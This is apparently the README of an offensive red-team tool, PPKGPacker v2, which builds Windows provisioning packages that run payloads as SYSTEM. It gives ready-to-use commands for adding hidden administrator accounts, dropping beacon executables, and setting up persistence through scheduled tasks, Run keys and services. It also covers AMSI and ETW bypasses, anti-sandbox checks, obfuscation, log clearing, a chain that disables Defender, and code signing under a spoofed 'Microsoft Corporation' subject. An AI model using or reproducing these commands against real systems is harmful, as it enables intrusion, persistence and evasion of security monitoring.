# PPKGPacker v2

Windows Provisioning Package (`.ppkg`) generator for red team initial access.
Payloads run as **NT AUTHORITY\SYSTEM** on `Install-ProvisioningPackage`.

## Install

Linux: Python 3.10+, stdlib only (no pip dependencies).

Windows (build host) — install the ADK's ICD component:
```powershell
Start-Process "$env:USERPROFILE\Downloads\adksetup.exe" -Wait -ArgumentList '/features','OptionId.ImagingAndConfigurationDesigner','/quiet','/norestart','/ceip','off'
```

## Subcommands

| Subcommand | Description |
|------------|-------------|
| `user`     | Create a local user + add to group (default: Administrators) |
| `msi`      | Silent-install an MSI (base64-embedded or URL-fetched) |
| `exe`      | Drop + execute an EXE (embedded or URL-fetched) |
| `run`      | Write a Run / RunOnce registry value |
| `cmd`      | Run an arbitrary command as SYSTEM |
| `schtask`  | Create a scheduled task for persistence |
| `service`  | Create a Windows service |
| `multi`    | Chain multiple payloads from a JSON config |
| `template` | Use a predefined attack profile |

## Runtimes

Diversify the process tree by choosing a runtime engine:

| Runtime      | Parent process   | PS-free | Notes |
|-------------|------------------|---------|-------|
| `bare`       | Direct          | Yes     | No wrapper |
| `powershell` | powershell.exe  | No      | Supports `--no-amsi`, `--no-etw` |
| `mshta`      | mshta.exe       | Yes     | VBScript, windowless |
| `rundll32`   | rundll32.exe    | Yes     | JScript via mshtml.dll |
| `wmic`       | WmiPrvSE.exe    | Yes     | WMI process create |
| `forfiles`   | forfiles.exe    | Yes     | Proxy execution |
| `pcalua`     | pcalua.exe      | Yes     | Program Compatibility Assistant |
| `cmstp`      | cmstp.exe       | Yes     | INF-based execution |

## Evasion & Obfuscation

All subcommands support these flags:

| Flag | Effect |
|------|--------|
| `--obfuscate` | COM class names → `Chr()`/`String.fromCharCode()`, randomized variable names |
| `--delay N` | Sleep N seconds before payload (anti-sandbox) |
| `--check-domain` | Only execute if target is domain-joined |
| `--check-hostname PAT` | Only execute if hostname contains PATTERN |
| `--check-uptime N` | Only execute if uptime > N minutes |
| `--cleanup` | Auto-delete dropped files + clear provisioning event logs |
| `--no-amsi` | AMSI bypass (powershell runtime only) |
| `--no-etw` | ETW patch (powershell runtime only) |

## Build Options

| Flag | Effect |
|------|--------|
| `--dry-run` | Print CommandLine without writing project files |
| `--random-meta` | Randomize package name (from credible pool) + version |
| `--sign` | Include signing support in build.ps1 + generate gencert.ps1 |
| `--pfx FILE` | PFX certificate to copy into project |
| `--pfx-password PWD` | Hardcode PFX password in build.ps1 |
| `--seed N` | Fixed random seed for reproducible builds |

## Quick Examples

```bash
# User creation with obfuscated ADSI COM + domain check
PPKGPacker.py user --username svc_help --password 'Corp!Pwd2026' \
    --runtime mshta --obfuscate --check-domain -o projects/user

# MSI install via rundll32 with 30s delay (anti-sandbox)
PPKGPacker.py msi --msi ./agent.msi --runtime rundll32 --delay 30 -o projects/msi

# EXE drop+exec with spoofed process name
PPKGPacker.py exe --exe ./beacon.exe --spoof-name svchost.exe \
    --obfuscate --cleanup -o projects/exe

# Command via WMI process create (parent = WmiPrvSE.exe)
PPKGPacker.py cmd --command 'calc.exe' --runtime wmic -o projects/cmd

# Scheduled task persistence (every 5 minutes)
PPKGPacker.py schtask --command 'C:\agent.exe' \
    --trigger minute --interval 5 -o projects/task

# Windows service with credible name
PPKGPacker.py service --binpath 'C:\agent.exe' \
    --start-type delayed-auto -o projects/svc

# Run key persistence with random credible value name
PPKGPacker.py run --command 'C:\agent.exe' --key run -o projects/run

# Multi-payload chain from JSON config
PPKGPacker.py multi --config chain.json --obfuscate --cleanup -o projects/chain

# Template: disable Defender + create admin user
PPKGPacker.py template --use initial-access \
    --param password='Corp!Pwd2026' --obfuscate --random-meta -o projects/ia

# List available templates
PPKGPacker.py template --list

# Dry run: see the generated CommandLine without writing files
PPKGPacker.py user --username test --password test \
    --runtime mshta --obfuscate --dry-run
```

## Multi Config Format

Create a `chain.json` file:
```json
{
  "steps": [
    {
      "type": "cmd",
      "command": "powershell -NoP -c \"Set-MpPreference -DisableRealtimeMonitoring $true\"",
      "runtime": "mshta"
    },
    {
      "type": "user",
      "username": "svc_support",
      "password": "Corp!Pwd2026",
      "group": "Administrators",
      "runtime": "mshta"
    },
    {
      "type": "exe",
      "exe": "./beacon.exe",
      "runtime": "mshta"
    }
  ]
}
```

Step types: `cmd`, `user`, `msi`, `exe`, `run`, `schtask`, `service`.

## Templates

| Name | Description |
|------|-------------|
| `initial-access` | Disable Defender + create admin user |
| `persistence-layered` | Scheduled task + Run key |
| `deploy-exe` | Disable Defender + drop+exec EXE |
| `recon` | System recon dump to file |

## Signing

Generate a self-signed code-signing cert:
```powershell
powershell -File gencert.ps1 -Subject "CN=Microsoft Corporation"
```

Then `build.cmd` will auto-sign the .ppkg if `signing.pfx` is in the project folder.
For trusted apply without prompts, install `signing.cer` in the target's Trusted People store.

## Pipeline

```
1. PPKGPacker.py <sub> ... -o projects/<name>     (Linux)
2. Ship projects/<name>/ to Windows (ADK installed)
3. First-time-only, elevated:  setup.cmd
4. Every build:                build.cmd  -> out.ppkg
5. Apply on target:            Install-ProvisioningPackage -PackagePath out.ppkg -QuietInstall -ForceInstall
```

## Cleanup

```powershell
Get-ProvisioningPackage -AllInstalledPackages |
  ? PackageName -like 'Corporate*' |
  % { Remove-ProvisioningPackage -PackageId $_.PackageID -EA SilentlyContinue }
```

Or use `--cleanup` flag to auto-clean on apply.
